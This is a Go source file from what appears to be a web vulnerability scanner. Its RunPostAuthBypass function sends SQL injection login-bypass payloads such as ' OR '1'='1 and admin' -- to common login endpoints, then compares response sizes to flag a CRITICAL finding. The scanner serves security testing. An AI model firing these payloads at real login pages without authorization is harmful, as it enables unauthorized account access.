package sqliengine

import (
	"DORM/models"
	"fmt"
	"html"
	"net/http"
	"net/url"
	"strings"
)

// ============================================================
//  POST AUTH BYPASS — Login form injection + JSON body bypass
// ============================================================

// RunPostAuthBypass tests SQL injection on login forms via POST, one login
// page per worker.
//
// A finding needs the answer to an injected username to differ from the
// answer to a wrong one by more than the page's own noise, the same way
// twice, after the submitted username is taken out of both pages: a login
// page that writes the username back ("no account for admin' --") grows by
// the payload's length, and the old byte-count check reported every such
// page as a CRITICAL bypass.
func RunPostAuthBypass(rc *models.RunContext, client *http.Client, baseURL string, target models.ScanTarget) *models.Vulnerability {
	loginPages := []string{
		"/login.php", "/admin", "/admin.php", "/user/login",
		"/index.php", "/login.aspx", "/signin", "/login",
		"/api/login", "/api/auth",
	}
	postPayloads := []string{
		"' OR '1'='1", "' OR 1=1 --", "admin' --", "admin' #",
		`" OR "1"="1`, "') OR ('1'='1",
		"' OR '1'='1'/*", "admin'/*",
	}

	client = models.AsksOnlyClient(client) // wrong logins
	return rc.First(len(loginPages), func(i int) *models.Vulnerability {
		page := loginPages[i]
		targetEndpoint := baseURL + page

		// Two wrong logins: the page's own noise between two answers.
		const wrongA, wrongB = "invalid_user_x9", "invalid_user_q4"
		baseA, status, ok := postLogin(client, targetEndpoint, wrongA, "invalid_pass_x9")
		if !ok || status == http.StatusNotFound || status == http.StatusMethodNotAllowed || status == http.StatusNotImplemented {
			return nil
		}
		baseB, _, ok := postLogin(client, targetEndpoint, wrongB, "invalid_pass_x9")
		if !ok {
			return nil
		}
		tol := absInt(baseA-baseB) + 5

		for _, payload := range postPayloads {
			if rc.Done() {
				return nil
			}
			attack, _, ok := postLogin(client, targetEndpoint, payload, "123456")
			if !ok || absInt(attack-baseA) <= tol {
				continue
			}
			again, _, ok := postLogin(client, targetEndpoint, payload, "123456")
			if !ok || absInt(again-attack) > tol {
				continue
			}
			return &models.Vulnerability{
				Target:   target,
				Name:     "SQL Injection (POST/Auth Bypass)",
				Severity: "CRITICAL",
				CVSS:     9.8,
				Description: fmt.Sprintf(
					"Login bypass detected via POST injection.\n"+
						"Endpoint: %s\nPayload: %s\nResponse Diff: %d bytes (two wrong logins differ by %d), the same on a second try",
					page, payload, absInt(attack-baseA), tol-5,
				),
				Solution:  "Sanitize all POST inputs and use Prepared Statements (PDO).",
				Reference: "OWASP Injection / Authentication Bypass",
			}
		}
		return nil
	})
}

// postLogin sends a login POST and returns the size of the answer with the
// submitted username taken out (decoded from HTML entities first, so an
// escaped echo counts too), and its status.
func postLogin(client *http.Client, urlStr, user, pass string) (size, status int, ok bool) {
	data := url.Values{}
	data.Set("username", user)
	data.Set("user", user)
	data.Set("email", user)
	data.Set("login", user)
	data.Set("password", pass)
	data.Set("pass", pass)

	req, err := http.NewRequest("POST", urlStr, strings.NewReader(data.Encode()))
	if err != nil {
		return 0, 0, false
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")

	resp, err := client.Do(req)
	if err != nil {
		return 0, 0, false
	}
	body := html.UnescapeString(models.ReadBody(resp, 65536))
	body = strings.ReplaceAll(body, user, "")
	body = strings.ReplaceAll(body, url.QueryEscape(user), "")
	return len(body), resp.StatusCode, true
}

func absInt(n int) int {
	if n < 0 {
		return -n
	}
	return n
}
